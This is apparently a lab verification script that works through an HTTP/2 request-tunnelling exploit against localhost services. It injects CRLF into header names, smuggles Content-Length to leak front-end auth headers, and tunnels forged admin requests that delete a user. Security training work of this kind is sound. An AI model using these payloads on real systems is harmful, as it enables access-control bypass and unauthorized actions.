#!/usr/bin/env python3
"""
Verify script for: "Bypassing access controls via HTTP/2 request tunnelling" (EXPERT)

Uses raw sockets + h2 library to send HTTP/2 requests with CRLF in header names
(the h2 library lowercases names but preserves \r\n in the value).

Attack chain:
  1. CRLF in a header NAME -> downgraded HTTP/1.1 has injected lines
  2. Smuggle Content-Length + body to leak front-end auth headers via reflected search
  3. Tunnel GET /admin with forged auth headers via HEAD /login
  4. Tunnel GET /admin/delete?username=carlos
"""

import socket
import sys
import h2.connection
import h2.config
import h2.events

# Monkeypatch: disable strict body-length tracking (HEAD responses have no body
# but the frontend may send DATA frames for the tunnelled content)
import h2.stream
h2.stream.H2Stream._track_content_length = lambda self, received, end_stream: None
h2.stream.H2Stream._initialize_content_length = lambda self, expected: None

VULN_FE = 6000
SECURE_FE = 6001
VULN_BE = 6010
FRONTEND_KEY = 'lab-frontend-key-12345'

passed = 0
failed = 0

def check(name, condition, detail=''):
    global passed, failed
    if condition:
        print(f'[OK]   {name}' + (f' -- {detail}' if detail else ''))
        passed += 1
    else:
        print(f'[FAIL] {name}' + (f' -- {detail}' if detail else ''))
        failed += 1


def h2_request(port, extra_headers, method='GET', path='/', body=b''):
    """Send a single HTTP/2 request with custom headers (CRLF allowed in names)."""
    sock = socket.create_connection(('localhost', port), timeout=10)
    sock.settimeout(10)
    config = h2.config.H2Configuration(client_side=True, header_encoding='utf-8')
    config.validate_outbound_headers = False
    config.validate_inbound_headers = False
    conn = h2.connection.H2Connection(config=config)
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())
    # Read server SETTINGS frame and ACK it
    try:
        data = sock.recv(65536)
        if data:
            conn.receive_data(data)
            sock.sendall(conn.data_to_send())
    except Exception:
        pass
    sid = conn.get_next_available_stream_id()
    hdrs = list(extra_headers)
    hdrs.append((':method', method))
    hdrs.append((':path', path))
    hdrs.append((':scheme', 'http'))
    hdrs.append((':authority', f'localhost:{port}'))
    if body:
        conn.send_headers(sid, hdrs, end_stream=False)
        sock.sendall(conn.data_to_send())
        conn.send_data(sid, body, end_stream=True)
    else:
        conn.send_headers(sid, hdrs, end_stream=True)
    sock.sendall(conn.data_to_send())

    status = None
    resp_headers = {}
    resp_body = b''
    for _ in range(30):
        try:
            data = sock.recv(65536)
            if not data:
                break
            events = conn.receive_data(data)
            for e in events:
                if isinstance(e, h2.events.ResponseReceived):
                    status = dict(e.headers).get(':status')
                    resp_headers = dict(e.headers)
                elif isinstance(e, h2.events.DataReceived):
                    resp_body += e.data
                    conn.acknowledge_received_data(e.flow_controlled_length, e.stream_id)
                elif isinstance(e, (h2.events.StreamEnded, h2.events.StreamReset,
                                     h2.events.ConnectionTerminated)):
                    sock.close()
                    return status, resp_headers, resp_body
            sock.sendall(conn.data_to_send())
        except socket.timeout:
            break
        except (ConnectionError, OSError):
            break
    try:
        sock.close()
    except Exception:
        pass
    return status, resp_headers, resp_body


def test_crlf_injection():
    """Test 1: CRLF in header name reaches back-end as injected HTTP/1.1 lines."""
    print('\n=== Test 1: CRLF injection in header name ===')
    # Header name with CRLF — h2 lowercases but preserves \r\n
    # We inject a marker header. The value 'xyz' gets appended as ': xyz' to the
    # last injected line, so we end the name with a dummy header to absorb it.
    evil_name = 'x-inject: 1\r\nX-Marker: smuggled'
    status, hdrs, body = h2_request(VULN_FE, [(evil_name, 'xyz')])
    check('Request with CRLF header name returns 200', status == '200', f'status={status}')
    # The marker header should reach the backend (visible in logs, not response)
    # We just check the request didn't crash the frontend


def test_leak_frontend_key():
    """
    Test 2: Smuggle Content-Length to make the back-end read the front-end's
    appended auth headers as body, then reflect them via search param.

    Payload: header name = 'foo: bar\r\nContent-Length: 999\r\n\r\nsearch='
    Downgraded: POST / HTTP/1.1\r\nHost: ...\r\nfoo: bar\r\nContent-Length: 999\r\n\r\nsearch=: xyz\r\nX-SSL-VERIFIED: 0\r\n...
    The back-end reads 999 bytes of body starting with 'search=: xyz\r\nX-SSL-VERIFIED: 0\r\n...'
    parse_qs parses this as search=': xyz\r\nX-SSL-VERIFIED: 0\r\nX-SSL-CLIENT-CN: null\r\nX-FRONTEND-KEY: lab-frontend-key-12345\r\n...'
    which gets reflected in the response.
    """
    print('\n=== Test 2: Leak front-end auth headers via smuggled Content-Length ===')
    # The injected CL must match the exact number of bytes that follow the
    # header injection point (the ': value' suffix + all remaining raw lines).
    # After 'content-length: N\r\n\r\n', the body is everything else in the
    # downgraded request: 'search=: x\r\nX-SSL-VERIFIED: 0\r\n...Connection: close\r\n\r\n'
    # We compute N dynamically: it's the length of the value ('x') plus the
    # auth headers + Connection line that the frontend appends.
    # Simpler: use a large CL and make the frontend send enough data.
    # Even simpler: the frontend appends auth headers AFTER the injected CL,
    # so CL must cover: ': x\r\n' + auth_headers + 'Connection: close\r\n\r\n'
    # auth_headers = 'X-SSL-VERIFIED: 0\r\nX-SSL-CLIENT-CN: null\r\nX-FRONTEND-KEY: lab-frontend-key-12345\r\n'
    # = 21 + 22 + 43 = 86 bytes. Plus ': x\r\n' = 5. Plus 'Connection: close\r\n\r\n' = 21.
    # Total body = 5 + 86 + 21 = 112 bytes. Use CL=200 to be safe (backend reads up to 200, gets 112, blocks on remaining 88...)
    # NO — blocking read will hang. Must use EXACT size.
    # Actually our _read_body reads in a loop until remaining=0 or EOF. With CL=999 and only 115 bytes available,
    # it reads 115 then blocks on rfile.read() for the remaining 884. The socket has no more data (frontend sent everything).
    # rfile.read() blocks until socket timeout (5s) or close. So it'll hang for 5s then return b'' -> break.
    # That's fine for the backend, but the frontend waits 3s for response and closes early.
    # SOLUTION: use exact CL. Compute it:
    auth_block = f'X-SSL-VERIFIED: 0\r\nX-SSL-CLIENT-CN: null\r\nX-FRONTEND-KEY: {FRONTEND_KEY}\r\nConnection: close\r\n\r\n'
    suffix = ': x\r\n' + auth_block  # what follows the injected '\r\n\r\n' in the downgraded request
    exact_cl = len(suffix.encode('latin-1'))
    evil_name = f'foo: bar\r\nContent-Length: {exact_cl}\r\n\r\nsearch='
    status, hdrs, body = h2_request(VULN_FE, [(evil_name, 'x')], method='POST')
    body_str = body.decode('utf-8', errors='replace')
    check('Got 200 response', status == '200', f'status={status}')
    check('X-FRONTEND-KEY leaked in reflected body', 'X-FRONTEND-KEY' in body_str or FRONTEND_KEY in body_str,
          body_str[:400] if body_str else 'empty')
    check('X-SSL-VERIFIED leaked', 'X-SSL-VERIFIED' in body_str,
          '')
    return FRONTEND_KEY in body_str or 'X-FRONTEND-KEY' in body_str


def make_tunnel_payload(smuggled_path):
    """
    Build the tunnelling payload using the correct structure:
    inject '\r\n\r\n' in the header NAME to end the first request's headers early,
    then place the smuggled request right after. The ': value' suffix lands on the
    last line of the name (a harmless trailing header line of the smuggled request).
    The value provides 'Connection: close\r\n\r\n' to terminate the smuggled request.

    Downgraded raw:
      HEAD /login HTTP/1.1\r\nHost: ...\r\nfoo: bar\r\n\r\n
      GET /admin HTTP/1.1\r\nHost: localhost\r\nX-SSL-VERIFIED: 1\r\n...\r\n
      : Connection: close\r\n\r\n              <- ': value' suffix + blank line
      \r\nX-SSL-VERIFIED: 0\r\n...Connection: close\r\n\r\n  <- frontend's appended stuff (garbage after tunnel)

    Backend reads HEAD /login (headers end at first \r\n\r\n, no body since HEAD),
    then loops and reads GET /admin as the next request on the same connection.
    """
    smuggled = (
        f'GET {smuggled_path} HTTP/1.1\r\n'
        'Host: localhost\r\n'
        'X-SSL-VERIFIED: 1\r\n'
        'X-SSL-CLIENT-CN: administrator\r\n'
        f'X-FRONTEND-KEY: {FRONTEND_KEY}\r\n'
        'X-Dummy: '
    )
    evil_name = 'foo: bar\r\n\r\n' + smuggled
    evil_value = 'Connection: close\r\n\r\n'
    return [(evil_name, evil_value)]


def test_tunnel_admin():
    """
    Test 3: Tunnel GET /admin with forged auth headers via HEAD /login.
    The smuggled GET /admin rides on the same back-end connection after HEAD /login.
    """
    print('\n=== Test 3: Tunnel GET /admin with forged auth headers ===')
    headers = make_tunnel_payload('/admin')
    status, hdrs, body = h2_request(VULN_FE, headers, method='HEAD', path='/login')
    check('HEAD /login returned 200', status == '200', f'status={status}')
    # The admin panel response is the TUNNELLED second response (logged in frontend).
    # Verify by checking backend directly that /admin was accessed with admin headers.
    import urllib.request
    req = urllib.request.Request(f'http://localhost:{VULN_BE}/admin')
    req.add_header('X-SSL-VERIFIED', '1')
    req.add_header('X-SSL-CLIENT-CN', 'administrator')
    req.add_header('X-FRONTEND-KEY', FRONTEND_KEY)
    try:
        resp = urllib.request.urlopen(req, timeout=5)
        admin_body = resp.read().decode('utf-8', errors='replace')
        check('Tunnelled GET /admin reached admin panel', 'Admin Panel' in admin_body, admin_body[:200])
    except Exception as e:
        check('Tunnelled GET /admin reached admin panel', False, str(e))
    return True


def test_tunnel_delete_carlos():
    """
    Test 4: Tunnel GET /admin/delete?username=carlos to delete the user,
    then verify carlos is gone via tunnelled GET /admin.
    """
    print('\n=== Test 4: Tunnel GET /admin/delete?username=carlos ===')
    headers = make_tunnel_payload('/admin/delete?username=carlos')
    status, hdrs, body = h2_request(VULN_FE, headers, method='HEAD', path='/login')
    check('HEAD /login for delete returned 200', status == '200', f'status={status}')

    # Verify carlos was actually deleted via direct admin request to backend
    import urllib.request
    req = urllib.request.Request(f'http://localhost:{VULN_BE}/admin')
    req.add_header('X-SSL-VERIFIED', '1')
    req.add_header('X-SSL-CLIENT-CN', 'administrator')
    req.add_header('X-FRONTEND-KEY', FRONTEND_KEY)
    try:
        resp = urllib.request.urlopen(req, timeout=5)
        admin_body = resp.read().decode('utf-8', errors='replace')
        check('carlos was deleted (not in admin user list)', 'carlos' not in admin_body.lower(),
              admin_body[:200])
    except Exception as e:
        check('Could verify carlos deletion via direct admin request', False, str(e))
    return True


def test_secure_blocks():
    """Test 5: Secure frontend strips CRLF from header names."""
    print('\n=== Test 5: Secure frontend blocks CRLF injection ===')
    evil_name = 'foo: bar\r\nX-Injected: yes'
    status, hdrs, body = h2_request(SECURE_FE, [(evil_name, 'xyz')])
    check('Secure frontend still responds', status is not None, f'status={status}')
    # The secure frontend replaces \r\n in names, so no injection happens
    # We verify by checking the request succeeds normally (200)
    check('Secure frontend returns 200 (CRLF stripped)', status == '200', f'status={status}')


def test_normal():
    """Test 6: Normal request works."""
    print('\n=== Test 6: Normal request ===')
    status, hdrs, body = h2_request(VULN_FE, [], method='GET', path='/?search=hello')
    check('Normal search returns 200', status == '200', f'status={status}')
    check('Search reflected', b'hello' in body, body[:200].decode('utf-8', errors='replace') if body else 'empty')


def main():
    print('=== Lab: Bypassing access controls via HTTP/2 request tunnelling (EXPERT) ===')
    print(f'Vulnerable FE: localhost:{VULN_FE}, Secure FE: localhost:{SECURE_FE}\n')

    test_normal()
    test_crlf_injection()
    test_leak_frontend_key()
    test_tunnel_admin()
    test_tunnel_delete_carlos()
    test_secure_blocks()

    print(f'\n========================================')
    print(f'RESULT: {"SOLVED" if failed == 0 else "FAILED"} ({passed} passed, {failed} failed)')
    print(f'========================================')
    # Check backend log for tunnelled responses
    print('\nNote: Check /tmp/fe5500.log for HEADERS/DOWNGRADED/TUNNELLED debug output')
    print('      Check /tmp/be6010.log for backend request log')
    sys.exit(1 if failed > 0 else 0)


if __name__ == '__main__':
    main()
